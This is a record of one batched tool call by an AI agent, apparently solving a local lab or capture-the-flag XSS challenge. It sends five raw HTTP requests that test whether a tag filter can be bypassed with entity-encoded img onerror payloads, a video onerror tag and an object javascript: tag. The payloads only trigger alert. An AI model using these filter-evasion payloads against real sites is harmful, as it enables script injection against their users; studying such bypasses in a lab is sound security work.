# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 用packet模式精确控制URL编码发送HTML实体绕过payload

## Params

```json
{"@action":"tool_compose","human_readable_thought":"用packet模式精确控制URL编码发送HTML实体绕过payload","identifier":"entity_encoded_tests","next_movements":[{"id":"retry_entity_with_encoded_amp","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"entity_decimal\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用%26编码\u0026符号发送\u0026#60;img src=x onerror=alert('XSS')\u0026#62;验证实体编码绕过标签过滤\",\"depends_on\":[],\"params\":{\"https\":\"auto\",\"timeout\":10,\"show-request\":\"yes\",\"packet\":\"GET /page?name=%26%2360%3Bimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%26%2362%3B HTTP/1.1\\r\\nHost: 127.0.0.1:32801\\r\\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\\r\\n\\r\\n\"}},{\"call_id\":\"entity_hex\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用十六进制实体\u0026#x3C;和\u0026#x3E;绕过标签过滤\",\"depends_on\":[],\"params\":{\"https\":\"auto\",\"timeout\":10,\"show-request\":\"yes\",\"packet\":\"GET /page?name=%26%23x3C%3Bimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%26%23x3E%3B HTTP/1.1\\r\\nHost: 127.0.0.1:32801\\r\\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\\r\\n\\r\\n\"}},{\"call_id\":\"entity_named\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用命名实体\u0026lt;和\u0026gt;绕过标签过滤\",\"depends_on\":[],\"params\":{\"https\":\"auto\",\"timeout\":10,\"show-request\":\"yes\",\"packet\":\"GET /page?name=%26lt%3Bimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%26gt%3B HTTP/1.1\\r\\nHost: 127.0.0.1:32801\\r\\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\\r\\n\\r\\n\"}},{\"call_id\":\"test_video_tag\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试video标签是否被过滤，若通过则用onerror触发alert\",\"depends_on\":[],\"params\":{\"https\":\"auto\",\"timeout\":10,\"show-request\":\"yes\",\"packet\":\"GET /page?name=%3Cvideo%20autofocus%20onerror%3Dalert(%27XSS%27)%20src%3Dx%3E HTTP/1.1\\r\\nHost: 127.0.0.1:32801\\r\\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\\r\\n\\r\\n\"}},{\"call_id\":\"test_object_tag\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试object标签是否被过滤\",\"depends_on\":[],\"params\":{\"https\":\"auto\",\"timeout\":10,\"show-request\":\"yes\",\"packet\":\"GET /page?name=%3Cobject%20data%3Djavascript%3Aalert(%27XSS%27)%3E HTTP/1.1\\r\\nHost: 127.0.0.1:32801\\r\\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\\r\\n\\r\\n\"}}]"}
```

